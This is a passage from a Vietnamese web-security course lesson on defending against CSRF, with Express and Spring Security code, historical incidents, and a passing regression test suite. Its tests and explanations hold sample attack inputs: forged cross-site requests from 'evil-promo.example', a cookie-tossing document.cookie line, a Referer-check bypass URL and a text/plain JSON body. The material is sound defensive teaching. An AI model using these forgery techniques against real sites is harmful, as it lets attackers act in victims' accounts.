      cookie: &#96;&#36;{sidAn}; &#36;{csrfCookieAn}&#96;,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': loginAn.body.signedCookieToken,
    },
    rawBody: JSON.stringify({ to: 'binh_sv', points: 10 }),
  });
  console.log('Signed Double-Submit hop le      =&gt; HTTP', rOkDouble.status, JSON.stringify(rOkDouble.body));
}</code></pre>

<div class="out">=== 1. SET-COOKIE AN TOAN SAU KHI DANG NHAP ===
Cookie phien: __Host-sid=&lt;256bit&gt;; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=28800
Cookie CSRF : __Host-csrf=&lt;nonce.hmac&gt;; Path=/; Secure; SameSite=Lax; Max-Age=28800

=== 2. CHAN FORM DOC CROSS-SITE VA SUBDOMAIN BI XSS ===
Cross-site POST  =&gt; HTTP 403 {"error":"CSRF_BLOCKED_ORIGIN","detail":"Chan boi Sec-Fetch-Site=cross-site"}
Subdomain XSS    =&gt; HTTP 403 {"error":"CSRF_BLOCKED_ORIGIN","detail":"Chan boi Sec-Fetch-Site=same-site"}

=== 3. CHAN TEXT/PLAIN, CHAN GET HUY LICH VA CHAN DUNG NHAM TOKEN NGUOI KHAC ===
Form text/plain  =&gt; HTTP 415 {"error":"Chi chap nhan Content-Type: application/json"}
GET huy lich     =&gt; HTTP 405 {"error":"Phai dung POST de huy lich"}
Token cua binh_sv =&gt; HTTP 403 {"error":"CSRF_TOKEN_INVALID"}

=== 4. CHAN COOKIE-TOSSING TREN SIGNED DOUBLE-SUBMIT COOKIE ===
Cookie gia khop header nhung sai HMAC =&gt; HTTP 403 {"error":"CSRF_DOUBLE_SUBMIT_INVALID"}

=== 5. REQUEST HOP LE DI QUA CA HAI CO CHE ===
Synchronizer Token hop le        =&gt; HTTP 200 {"ok":true,"user":"an_sv","newEmail":"an.new@fpt.edu.vn"}
Signed Double-Submit hop le      =&gt; HTTP 200 {"ok":true,"from":"an_sv","to":"binh_sv","transferred":10}</div>

<p><em>Giải thích nhanh cú pháp Node.js:</em> (1) <code>crypto.timingSafeEqual(bufA, bufB)</code> sẽ ném lỗi nếu hai <code>Buffer</code> khác độ dài byte, nên hàm <code>safeEqualText</code> luôn kiểm <code>bufA.length !== bufB.length</code> trước; (2) <code>crypto.createHmac('sha256', hmacSecret)</code> ký chuỗi <code>sidHash + "!" + nonce</code> bằng khoá bí mật chỉ server có (dấu <code>!</code> tách rõ ranh giới hai trường); (3) <code>import.meta.url === pathToFileURL(process.argv[1]).href</code> là cách viết chuẩn ESM để chỉ chạy đoạn demo khi bạn gõ <code>node 03-...mjs</code> trực tiếp, còn khi file test <code>import</code> vào thì không chạy đoạn in log đó.</p>

<h3>Trong Node.js (Express &amp; Next.js) — và Bên Spring Boot (Java)</h3>
<p><strong>Cảnh báo npm quan trọng cho lập trình viên Node.js:</strong> rất nhiều hướng dẫn Express cũ bảo bạn cài gói <code>csurf</code>. <strong>Tuyệt đối KHÔNG cài <code>csurf</code></strong> cho dự án mới — gói này đã chính thức bị <strong>ngừng bảo trì và lưu trữ (deprecated &amp; archived) từ năm 2022</strong> do lỗi thiết kế và lỗ hổng bảo mật không còn được vá. Thay vào đó, với Express bạn chỉ cần viết một middleware gọn khoảng 30 dòng (kết hợp <code>Sec-Fetch-Site</code> + khớp chính xác <code>Origin</code> + token phiên/HMAC y hệt Demo 3) hoặc dùng thư viện hiện đại đang được duy trì như <code>csrf-csrf</code> (Signed Double-Submit Cookie) hay <code>csrf-sync</code> (Synchronizer Token).</p>
<p>Dưới đây là cách cắm chính logic của Demo 3 vào một ứng dụng Express thật (đoạn này không chạy trực tiếp trong bài; cùng hành vi với Demo 3 ở trên):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Middleware chống CSRF cho Express (đoạn minh hoạ; hành vi fail-closed giống Demo 3)</span>
import crypto from 'node:crypto';

const SAFE_METHODS = new Set(['GET', 'HEAD', 'OPTIONS']);
const ALLOWED_ORIGINS = new Set([process.env.APP_ORIGIN || 'https://app.labflow.vn']);

function timingSafeMatch(a, b) {
  if (typeof a !== 'string' || typeof b !== 'string') return false;
  const x = Buffer.from(a, 'utf8');
  const y = Buffer.from(b, 'utf8');
  return x.length === y.length &amp;&amp; crypto.timingSafeEqual(x, y);
}

export function csrfGuard(req, res, next) {
  if (SAFE_METHODS.has(req.method)) return next();

  <span class="tok-comment">// 1. Kiểm Fetch Metadata + Origin/Referer khớp chính xác (thiếu cả hai thì chặn — fail closed)</span>
  <span class="tok-comment">// Mặc định chặt khi UI và API cùng origin; nếu SPA gọi api.labflow.vn,</span>
  <span class="tok-comment">// cho phép 'same-site' CHỈ KHI Origin nằm trong ALLOWED_ORIGINS.</span>
  const fetchSite = (req.get('sec-fetch-site') || '').toLowerCase();
  if (fetchSite &amp;&amp; fetchSite !== 'same-origin' &amp;&amp; fetchSite !== 'none') {
    return res.status(403).json({ error: 'CSRF_BLOCKED_FETCH_SITE' });
  }
  const origin = req.get('origin');
  const referer = req.get('referer');
  let sourceOrigin = null;
  if (origin) {
    sourceOrigin = origin;
  } else if (referer) {
    try { sourceOrigin = new URL(referer).origin; } catch { sourceOrigin = null; }
  }
  if (!sourceOrigin || !ALLOWED_ORIGINS.has(sourceOrigin)) {
    return res.status(403).json({ error: 'CSRF_BLOCKED_ORIGIN' });
  }

  <span class="tok-comment">// 2. Ép chặt Content-Type là application/json trên các route API JSON</span>
  if (!req.is('application/json')) {
    return res.status(415).json({ error: 'UNSUPPORTED_MEDIA_TYPE' });
  }

  <span class="tok-comment">// 3. Chốt chặn cuối: đối chiếu Synchronizer Token gắn trong req.session (cấp lúc đăng nhập)</span>
  const sent = req.get('x-csrf-token') || '';
  const expected = req.session?.csrfToken || '';
  if (!expected || !timingSafeMatch(sent, expected)) {
    return res.status(403).json({ error: 'CSRF_TOKEN_INVALID' });
  }
  return next();
}</code></pre>
<p><em>Lưu ý cách Bước 1 và Bước 3 phối hợp với nhau:</em> Bước 1 kiểm <code>Origin</code> trước, dự phòng bằng origin tách từ <code>Referer</code>, và <strong>chặn ngay (fail closed, 403)</strong> khi thiếu cả hai hoặc nguồn không nằm trong danh sách trắng (chặn luôn <code>Origin: null</code>) — khớp hoàn toàn với Demo 3 và bảng "vá nửa vời" ở phần cuối. Bước 3 dùng Synchronizer Token riêng theo phiên làm chốt chặn mật mã cuối cùng.</p>

<p><strong>Còn bên Next.js thì sao?</strong> Trong Next.js App Router, <strong>Server Actions</strong> mặc định chỉ nhận <code>POST</code> và tự động đối chiếu header <code>Origin</code> với <code>Host</code> (hoặc <code>X-Forwarded-Host</code>) để chặn gọi liên trang ngay từ đầu. <em>Tuy nhiên</em>, các <strong>Route Handler</strong> tự viết trong <code>app/api/**/route.ts</code> thì <strong>KHÔNG</strong> có sẵn lớp chặn này — mọi Route Handler dùng cookie cho <code>POST</code>/<code>PUT</code>/<code>PATCH</code>/<code>DELETE</code> vẫn cần gắn đúng lớp kiểm tra <code>Sec-Fetch-Site</code> + <code>Origin</code> + token CSRF như trên! (Xem thêm về App Router ở <a href="/courses/nextjs">khoá Next.js</a>.)</p>

<p><strong>Bên Spring Boot (Java — Spring Security 6 / Spring Boot 3):</strong> Spring Security bật sẵn lớp chống CSRF <strong>mặc định (ON by default)</strong> cho mọi phương thức ghi (<code>POST</code>, <code>PUT</code>, <code>PATCH</code>, <code>DELETE</code>) thông qua bộ lọc <code>CsrfFilter</code> và Synchronizer Token (<code>HttpSessionCsrfTokenRepository</code>). Nếu bạn dùng Thymeleaf render form trên server, Thymeleaf thậm chí tự chèn luôn ô ẩn <code>_csrf</code>! Còn khi nối Spring Boot với frontend SPA (React/Next.js) dùng cookie phiên, hướng dẫn SPA chính thức của Spring Security 6 yêu cầu ghép đủ <strong>3 mảnh</strong>: (1) <code>CookieCsrfTokenRepository.withHttpOnlyFalse()</code> để JS cùng origin đọc được <code>XSRF-TOKEN</code>, (2) lớp handler tuỳ biến ~15 dòng (<code>SpaCsrfTokenRequestHandler</code>, kế thừa <code>CsrfTokenRequestAttributeHandler</code> và uỷ thác <code>XorCsrfTokenRequestAttributeHandler</code> trong trang tài liệu Spring Security dẫn ở cuối bài) để vừa giữ cơ chế che XOR chống BREACH cho form, vừa nhận gọn header <code>X-XSRF-TOKEN</code>, và (3) bộ lọc <strong><code>CsrfCookieFilter</code></strong> gắn sau <code>BasicAuthenticationFilter</code>. Vì sao bắt buộc phải có <code>CsrfCookieFilter</code>? Vì từ Spring Security 6, CSRF token được tải <strong>trễ (deferred)</strong> theo mặc định — nếu không gọi <code>csrfToken.getToken()</code> trong <code>CsrfCookieFilter</code>, cookie <code>XSRF-TOKEN</code> sẽ không được ghi ở request đầu tiên và SPA lập tức ăn lỗi <code>403 Forbidden</code> ngay lần <code>POST</code> đầu! Dưới đây là cấu hình đầy đủ theo tài liệu Spring Security 6 (đoạn Java minh hoạ — không chạy trong bài; cùng nguyên lý phòng thủ như Demo 3):</p>

<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Spring Security 6 — chống CSRF cho SPA xác thực bằng cookie</span>
<span class="tok-comment">// (Đoạn minh hoạ không chạy trong bài; theo đúng tài liệu Spring Security 6 SPA Reference)</span>
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            .csrf(csrf -&gt; csrf
                <span class="tok-comment">// Mở cookie XSRF-TOKEN cho JS cùng origin đọc (còn JSESSIONID vẫn giữ HttpOnly!)</span>
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
                <span class="tok-comment">// Hỗ trợ cơ chế che XOR chống BREACH của Spring Security 6 + header X-XSRF-TOKEN</span>
                .csrfTokenRequestHandler(new SpaCsrfTokenRequestHandler())
            )
            <span class="tok-comment">// Bắt buộc ở Spring Security 6: buộc nạp CsrfToken tải trễ để gửi cookie XSRF-TOKEN</span>
            .addFilterAfter(new CsrfCookieFilter(), BasicAuthenticationFilter.class)
            .authorizeHttpRequests(auth -&gt; auth
                .requestMatchers("/auth/login", "/public/**").permitAll()
                .anyRequest().authenticated()
            );
        return http.build();
    }
}

final class CsrfCookieFilter extends OncePerRequestFilter {
    @Override
    protected void doFilterInternal(
            HttpServletRequest request, HttpServletResponse response, FilterChain filterChain)
            throws ServletException, IOException {
        CsrfToken csrfToken = (CsrfToken) request.getAttribute("_csrf");
        <span class="tok-comment">// Gọi getToken() để buộc Spring ghi giá trị token vào header Set-Cookie XSRF-TOKEN</span>
        csrfToken.getToken();
        filterChain.doFilter(request, response);
    }
}</code></pre>
<p><em>Giải thích nhanh cú pháp Java:</em> <code>@Configuration</code> đánh dấu đây là lớp cấu hình của Spring; <code>@Bean</code> báo Spring đăng ký đối tượng <code>SecurityFilterChain</code> trả về vào container; còn <code>csrf -&gt; csrf.csrfTokenRepository(...)</code> là biểu thức lambda (hàm ẩn danh gọn) truyền khối tuỳ biến trực tiếp vào DSL của Spring Security 6 (thay cho kiểu nối chuỗi <code>.and()</code> cũ).</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — chép bừa dòng <code>.csrf(csrf -&gt; csrf.disable())</code> bên Spring Boot trong khi app vẫn xác thực bằng cookie!</strong> Rất nhiều video hướng dẫn nhanh tắt phăng CSRF ngay giây phút gọi <code>POST</code> trên Postman bị <code>403 Forbidden</code>. Khi nào mới ĐƯỢC PHÉP tắt <code>CsrfFilter</code>? <strong>Chỉ khi</strong> service là REST API thuần phi trạng thái (<code>SessionCreationPolicy.STATELESS</code>) xác thực <em>duy nhất</em> qua header tường minh như <code>Authorization: Bearer &lt;jwt&gt;</code> và <strong>không hề đọc bất kỳ cookie đăng nhập hay refresh cookie nào</strong>. Hễ còn dùng cookie (kể cả cookie refresh <code>HttpOnly</code> ở <code>/auth/refresh</code>!), tuyệt đối giữ chống CSRF luôn BẬT.</p></div>

<h3>Góc kẻ xấu: các vụ CSRF thật trong lịch sử, biến thể nâng cao, cách phát hiện và bản đồ Chương 5</h3>
<p>CSRF không phải lý thuyết trên giấy — trước khi token CSRF và <code>SameSite</code> trở thành chuẩn mặc định, hàng loạt ông lớn web từng dính đòn nặng:</p>
<ul>
  <li><strong>Netflix (tháng 10/2006):</strong> nhà nghiên cứu bảo mật Dave Goldsmith (Matasano Security) công bố lỗ hổng CSRF trong ứng dụng web của Netflix. Khi người dùng đang đăng nhập Netflix, chỉ cần ghé một trang web độc là trang đó âm thầm gửi request thêm phim vào danh sách thuê DVD hoặc đổi thông tin tài khoản (kể cả email và địa chỉ giao hàng trong các bản trình diễn khai thác được báo cáo).</li>
  <li><strong>Cướp bộ lọc email trên Gmail (2007):</strong> một lỗ hổng CSRF nổi tiếng tại endpoint tạo bộ lọc (filter) của Gmail cho phép trang web độc âm thầm tạo quy tắc tự động chuyển tiếp thư đến trên hộp thư nạn nhân đang đăng nhập. Vì email khôi phục mật khẩu của ngân hàng, trang quản trị VPS hay tên miền đều chảy qua Gmail, một bộ lọc chuyển tiếp ngầm có thể kéo sập dây chuyền hàng loạt tài khoản khác.</li>
  <li><strong>YouTube &amp; sự ra đời của header <code>Origin</code> (2008):</strong> trong báo cáo năm 2008 tại Đại học Princeton (<em>"Cross-Site Request Forgeries: Exploitation and Prevention"</em>), William Zeller và Edward W. Felten ghi nhận lỗ hổng CSRF trên gần như mọi thao tác của người dùng đã đăng nhập trên YouTube (thêm video yêu thích, theo dõi kênh, nhắn tin, gắn cờ). Riêng biệt cũng trong năm 2008, nhóm nghiên cứu Đại học Stanford (Adam Barth, Collin Jackson và John C. Mitchell) công bố công trình kinh điển <em>"Robust Defenses for Cross-Site Request Forgery"</em> phân tích các biện pháp phòng thủ CSRF thực tế (kể cả Login CSRF) và đề xuất header HTTP <code>Origin</code> — thứ sau này trở thành nền móng bảo mật của trình duyệt cho cả CSRF lẫn CORS (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>)!</li>
</ul>

<p><strong>Bốn biến thể CSRF nâng cao mà phỏng vấn viên rất thích hỏi xoáy:</strong></p>
<ul>
  <li><strong>Login CSRF (giả mạo đăng nhập):</strong> điều gì xảy ra nếu kẻ xấu làm form giả gửi tới <code>POST /auth/login</code> kèm <em>tài khoản của chính kẻ xấu</em>? Trình duyệt nạn nhân bị âm thầm đăng nhập vào tài khoản của kẻ xấu mà không hay biết! Mọi thứ nạn nhân làm sau đó (tải tài liệu riêng lên, lưu thẻ thanh toán, lịch sử tìm kiếm) đều đổ thẳng vào tài khoản kẻ xấu xem được. Cách phòng: áp kiểm tra <code>Sec-Fetch-Site</code> / <code>Origin</code> (và token CSRF tiền phiên) cho cả <code>POST /auth/login</code>!</li>
  <li><strong>Cookie Tossing (cấy cookie từ subdomain anh em):</strong> kẻ xấu tìm thấy XSS hoặc chiếm một subdomain bỏ quên (<code>promo.labflow.vn</code>) rồi chạy <code>document.cookie = "csrf=attacker123; Domain=labflow.vn; Path=/"</code>, phá vỡ hoàn toàn Double-Submit Cookie không chữ ký. Cách phòng: dùng tiền tố <code>__Host-</code> (cấm gắn <code>Domain</code>) + ký HMAC gắn với phiên.</li>
  <li><strong>JSON CSRF qua <code>text/plain</code>:</strong> đã chứng minh ở Demo 1 — chặn gọn bằng cách trả <code>415 Unsupported Media Type</code> nếu <code>Content-Type</code> không đúng là <code>application/json</code>.</li>
  <li><strong>XSS hạ gục mọi lớp chống CSRF:</strong> nếu <code>app.labflow.vn</code> dính XSS, mã JS độc chạy ngay trên cùng origin, qua mặt <code>Sec-Fetch-Site: same-origin</code>, đọc luôn token CSRF trong DOM hoặc cookie rồi gọi API hợp lệ. Đừng bao giờ coi CSRF token là thay thế cho chống XSS (Chương 2).</li>
</ul>

<p><strong>Kỹ sư bảo mật phát hiện và kiểm thử CSRF như thế nào (thủ công + công cụ nghề)?</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Soi cookie &amp; kiểu xác thực</span><span class="lz-d">Mở Chrome DevTools → thẻ <em>Application</em> → <em>Cookies</em>. Kiểm tra mọi cookie phiên/refresh đã có rõ <code>SameSite=Lax</code> (hoặc <code>Strict</code>), <code>HttpOnly</code>, <code>Secure</code> và không đặt <code>Domain</code> rộng chưa.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Soi từng thao tác ghi dữ liệu</span><span class="lz-d">Trong thẻ <em>Network</em>, bấm thử đổi email, xoá lịch, chuyển điểm. Kiểm: có thao tác ghi nào dùng <code>GET</code> không? Nếu xoá/sửa <code>X-CSRF-Token</code> hoặc đổi <code>Origin</code> sang trang lạ, server có trả <code>403</code> không?</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Thử PoC cục bộ hoặc dùng proxy</span><span class="lz-d">Trên app thử cục bộ của chính bạn, mở một trang form tự submit từ origin cục bộ khác (hoặc dùng trình tạo PoC CSRF của <strong>Burp Suite</strong> / quy tắc quét Anti-CSRF của <strong>OWASP ZAP</strong>) để xác nhận server chặn sạch request liên trang.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Tự động hoá trong CI bằng SAST + test</span><span class="lz-d">Chạy quy tắc Semgrep/CodeQL (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>) để bắt dòng <code>csrf().disable()</code> hay thiếu middleware CSRF, kết hợp bộ test hồi quy như Demo 4 trên mọi pull request.</span></div>
</div>

<p><strong>Vị trí Bài 5.1 trong Chương 5 (trình duyệt giúp được gì — và không giúp được gì):</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">5.1</span><div class="lz-nbody"><div class="lz-ntitle">CSRF &amp; SameSite (Bạn đang ở đây)</div><div class="lz-nsub">Ngăn trang web khác mượn cookie trình duyệt người dùng để giả mạo thao tác thay đổi dữ liệu.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Cấu hình CORS sai</a></div><div class="lz-nsub">Khi đặt ẩu <code>Access-Control-Allow-Origin</code> + <code>Credentials</code> khiến trang độc không chỉ gửi lệnh mà còn <em>đọc luôn</em> dữ liệu trả về.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Clickjacking và nhúng khung</a></div><div class="lz-nsub">Lừa người dùng tự bấm vào nút thật của trang bạn nằm trong một <code>&lt;iframe&gt;</code> tàng hình — vượt qua cả token CSRF vì cú bấm diễn ra ngay trong origin thật!</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Checklist header bảo mật</a></div><div class="lz-nsub">Khoá chặt HSTS, <code>X-Content-Type-Options: nosniff</code>, <code>Referrer-Policy</code> và tự kiểm bằng lệnh <code>curl</code>.</div></div></div>
</div>

<h3>Khoá chặt bằng bộ test hồi quy chống CSRF tự động</h3>
<p>Bản vá bảo mật rất hay "bốc hơi" sau vài tuần refactor — ai đó thêm một route mới, nới quy tắc CORS hay bỏ nhầm một dòng middleware lúc chạy deadline. Hãy viết test tự động bằng <code>node:test</code> có sẵn để CI chặn ngay mọi PR vô tình mở lại CSRF. Chạy <code>chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</span>
<span class="tok-comment">// Chạy cục bộ: node --test chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</span>
<span class="tok-comment">// Bộ test hồi quy tự động khóa 7 yêu cầu chống CSRF không bao giờ bị mở lại.</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import { createHardenedLabFlowApp } from './03-phong-thu-da-lop-csrf.mjs';

function loginAs(app, username) {
  const res = app.handleRequest({
    method: 'POST',
    path: '/auth/login',
    rawBody: JSON.stringify({ username }),
  });
  assert.equal(res.status, 200);
  const [sidCookie, csrfCookie] = res.headers['Set-Cookie'];
  return {
    sidPair: sidCookie.split(';')[0],
    csrfPair: csrfCookie.split(';')[0],
    sidHeaderFull: sidCookie,
    syncToken: res.body.csrfToken,
    signedToken: res.body.signedCookieToken,
  };
}

test('1. Cookie phien dat du __Host-, HttpOnly, Secure, SameSite=Lax', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  assert.match(an.sidHeaderFull, /^__Host-sid=/);
  assert.match(an.sidHeaderFull, /HttpOnly/i);
  assert.match(an.sidHeaderFull, /Secure/i);
  assert.match(an.sidHeaderFull, /SameSite=Lax/i);
  assert.doesNotMatch(an.sidHeaderFull, /Domain=/i);
});

test('2. Chan request cross-site bang Sec-Fetch-Site va Origin', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const res = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://evil-promo.example',
      'sec-fetch-site': 'cross-site',
      'content-type': 'application/json',
      'x-csrf-token': an.syncToken,
    },
    rawBody: JSON.stringify({ newEmail: 'hacker@evil-promo.example' }),
  });
  assert.equal(res.status, 403);
  assert.equal(res.body.error, 'CSRF_BLOCKED_ORIGIN');
});

test('3. Chan subdomain cung site (promo.labflow.vn) khi thieu same-origin', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const res = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://promo.labflow.vn',
      'sec-fetch-site': 'same-site',
      'content-type': 'application/json',
      'x-csrf-token': an.syncToken,
    },
    rawBody: JSON.stringify({ newEmail: 'sub@promo.labflow.vn' }),
  });
  assert.equal(res.status, 403);
});

test('4. Chan Synchronizer Token thieu hoac thuoc phien nguoi khac', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const binh = loginAs(app, 'binh_sv');
  const res = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': binh.syncToken,
    },
    rawBody: JSON.stringify({ newEmail: 'wrong@fpt.edu.vn' }),
  });
  assert.equal(res.status, 403);
  assert.equal(res.body.error, 'CSRF_TOKEN_INVALID');
});

test('5. Chan form text/plain gia JSON (HTTP 415) va chan GET huy lich (HTTP 405)', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const resText = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'text/plain',
      'x-csrf-token': an.syncToken,
    },
    rawBody: '{"newEmail":"hacker@evil.example","pad":"="}',
  });
  assert.equal(resText.status, 415);

  const resGet = app.handleRequest({
    method: 'GET',
    path: '/api/bookings/cancel?id=42',
    headers: { cookie: an.sidPair },
  });
  assert.equal(resGet.status, 405);
});

test('6. Chan cookie-tossing gia mao khong co chu ky HMAC hop le', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const res = app.handleRequest({
    method: 'POST',
    path: '/api/transfer-points',
    headers: {
      cookie: &#96;&#36;{an.sidPair}; __Host-csrf=tossed.invalid&#96;,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': 'tossed.invalid',
    },
    rawBody: JSON.stringify({ to: 'hacker_sv', points: 50 }),
  });
  assert.equal(res.status, 403);
  assert.equal(res.body.error, 'CSRF_DOUBLE_SUBMIT_INVALID');
});

test('7. Cho phep thao tac hop le voi Synchronizer Token va Signed Double-Submit Cookie', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');

  const okSync = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': an.syncToken,
    },
    rawBody: JSON.stringify({ newEmail: 'an.verified@fpt.edu.vn' }),
  });
  assert.equal(okSync.status, 200);
  assert.equal(okSync.body.newEmail, 'an.verified@fpt.edu.vn');

  const okDouble = app.handleRequest({
    method: 'POST',
    path: '/api/transfer-points',
    headers: {
      cookie: &#96;&#36;{an.sidPair}; &#36;{an.csrfPair}&#96;,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': an.signedToken,
    },
    rawBody: JSON.stringify({ to: 'binh_sv', points: 10 }),
  });
  assert.equal(okDouble.status, 200);
  assert.equal(okDouble.body.transferred, 10);
});</code></pre>

<div class="out">✔ 1. Cookie phien dat du __Host-, HttpOnly, Secure, SameSite=Lax (4.058792ms)
✔ 2. Chan request cross-site bang Sec-Fetch-Site va Origin (0.327833ms)
✔ 3. Chan subdomain cung site (promo.labflow.vn) khi thieu same-origin (0.159416ms)
✔ 4. Chan Synchronizer Token thieu hoac thuoc phien nguoi khac (0.650417ms)
✔ 5. Chan form text/plain gia JSON (HTTP 415) va chan GET huy lich (HTTP 405) (0.314042ms)
✔ 6. Chan cookie-tossing gia mao khong co chu ky HMAC hop le (0.223666ms)
✔ 7. Cho phep thao tac hop le voi Synchronizer Token va Signed Double-Submit Cookie (0.182208ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 80.798583</div>

<h3>Ở công ty làm thế nào</h3>
<p>Khi đi thực tập OJT hay làm kỹ sư backend, người duyệt PR (code reviewer) thường rà theo một checklist CSRF rất cụ thể trước khi bấm phê duyệt:</p>
<ul>
  <li><strong>Gắn middleware mặc định toàn cục (global by default):</strong> bật lớp chống CSRF + kiểm tra <code>Sec-Fetch-Site</code>/<code>Origin</code> cho toàn bộ route ghi dữ liệu có đọc cookie, thay vì trông chờ dev nhớ gắn thủ công lên từng controller. Bất kỳ ngoại lệ nào (ví dụ webhook thanh toán từ bên ngoài có xác thực chữ ký HMAC riêng) đều phải ghi rõ vào danh sách ngoại lệ có lý do.</li>
  <li><strong>Rà mọi route có đọc cookie:</strong> kể cả dự án dùng JWT, nhớ rằng <code>POST /auth/refresh</code> và <code>POST /auth/logout</code> vẫn đọc cookie — phải khoá chúng bằng <code>SameSite=Lax</code>, <code>Path=/auth</code> và kiểm tra <code>Origin</code>/<code>Sec-Fetch-Site</code>.</li>
  <li><strong>Chặn 6 kiểu "vá nửa vời" hay lọt PR:</strong> đối chiếu bảng dưới đây để không bao giờ viết phải những bản vá tưởng đủ mà vẫn thủng:</li>
</ul>

<table>
  <thead>
    <tr>
      <th>Cách làm tưởng đủ — thực tế CHƯA ĐỦ</th>
      <th>Vì sao kẻ xấu vẫn vượt qua được?</th>
      <th>Cách làm đúng chuẩn production</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Chỉ đổi endpoint từ <code>GET</code> sang <code>POST</code></td>
      <td>Form ẩn <code>&lt;form method="POST"&gt;</code> vẫn gửi liên trang mà không cần CORS preflight</td>
      <td><code>SameSite=Lax</code> + <code>Sec-Fetch-Site</code>/<code>Origin</code> + token CSRF</td>
    </tr>
    <tr>
      <td>Chỉ dựa vào <code>SameSite=Lax</code> (hoặc bỏ trống <code>SameSite</code>)</td>
      <td>Bỏ trống <code>SameSite</code> khiến Firefox &amp; Safari không hề có bảo vệ (đều không mặc định <code>Lax</code>) cộng thêm cửa sổ 2 phút <code>Lax+POST</code> trên Chrome; kể cả khi đặt rõ <code>Lax</code> vẫn lọt <code>GET</code> đổi dữ liệu và subdomain cùng site</td>
      <td>Khai báo rõ <code>SameSite=Lax</code> VÀ kiểm tra nguồn gốc + token CSRF phía server</td>
    </tr>
    <tr>
      <td>Kiểm <code>referer.includes('labflow.vn')</code> hoặc cho qua khi thiếu <code>Referer</code></td>
      <td>Vượt dễ bằng <code>https://evil.example/?labflow.vn</code> hoặc <code>&lt;meta name="referrer" content="no-referrer"&gt;</code></td>
      <td>Tách URL rồi so khớp chính xác <code>origin === 'https://app.labflow.vn'</code> + thiếu thì chặn (fail closed)</td>
    </tr>
    <tr>
      <td>Parse JSON mà không kiểm chặt <code>Content-Type</code></td>
      <td>Form HTML <code>enctype="text/plain"</code> nhét lậu JSON hợp lệ mà không kích hoạt CORS preflight</td>
      <td>Ép đúng <code>Content-Type: application/json</code> (sai thì trả <code>415</code>)</td>
    </tr>
    <tr>
      <td>Double-Submit Cookie không ký HMAC và không có <code>__Host-</code></td>
      <td>Subdomain anh em bị XSS cấy sẵn cookie trùng với header giả</td>
      <td>Ký HMAC gắn vào phiên + dùng tiền tố <code>__Host-</code> (hoặc Synchronizer Token)</td>
    </tr>
    <tr>
      <td>Dùng một token CSRF tĩnh dùng chung hoặc so bằng <code>===</code></td>
      <td>Kẻ xấu lấy một lần là dùng cho mọi nạn nhân, hoặc rò từng byte qua thời gian phản hồi</td>
      <td>Sinh token ngẫu nhiên 256-bit/HMAC riêng từng phiên, xoay khi đăng nhập, so bằng <code>crypto.timingSafeEqual</code></td>
    </tr>
  </tbody>
</table>

